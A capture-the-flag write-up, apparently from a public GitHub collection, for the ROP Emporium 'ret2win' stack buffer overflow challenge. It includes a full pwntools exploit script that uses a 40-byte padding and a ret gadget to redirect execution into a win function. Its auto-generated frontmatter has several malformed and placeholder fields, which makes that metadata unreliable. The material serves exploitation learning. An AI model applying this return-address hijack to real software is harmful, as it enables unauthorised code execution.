---
title: "ret2win"
contest: "Unknown CTF"
year: "2025"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "thon"
key_payload: "from pwn import * / pwntools and we took the flag!"
one_liner: "ret2win"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-ret2win.full.md"
meta_path: "Unknown CTF-ret2win.meta.md"
images_removed: true
images_removed_count: 6
schema_version: "v3.1.0-GitHub-Import"
summary: "ret2win"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 1
images_count: 6
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/V3innn/ctf-writeups/blob/main/rop_emporium/ret2win/README.md"
wp_author: "V3innn"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（V3innn-ctf）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: V3innn-ctf"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# ret2win

# ret2win 

This challenge is an easy buffer overflow attack.

## Basic file checks
The NX is enabled, so we can't execute code in the stack to do a shellcode attack 
![Alt Text](img/checksec.png)

## View the Source Code
So we disassemble it and we saw that is a ret2win() function
which it prints the flag when it be called
![Alt Text](img/ret2win_func.png)

The problem here it is that the ret2win() func, is never called by the main
so we are not able to get the flag. That's where the ret2win attack comes (obviously).

## Exploit
The first thing that we want to do is to crash the program to be able to control it.
We found the the offset to be 40 with pwndbg

We need a ret gadget to return to cause it's a x64 bit binary and not x32
We found it with ropper
![Alt Text](img/ret_gadget.png)

After these we wrote a simply python script with pwntools and we took the flag!
```python
#!/usr/bin/env python3 
from pwn import *

elf = context.binary = ELF('./ret2win', checksec=False)
p = process(elf.path)

padding = b"A" * 40
ret_gadget = 0x40053e #ret address

payload = flat(
        padding,
        ret_gadget,
        elf.symbols.ret2win
        )

p.sendlineafter(b'>', payload)
success(p.recvall())
```

![Alt Text](img/successful_pwntools_exploit.png)

We even write a manual exploit in terminal using python2 that has a lot of fun.
![Alt Text](img/python2_manualexploit.png)
![Alt Text](img/successful_manualexploit.png)
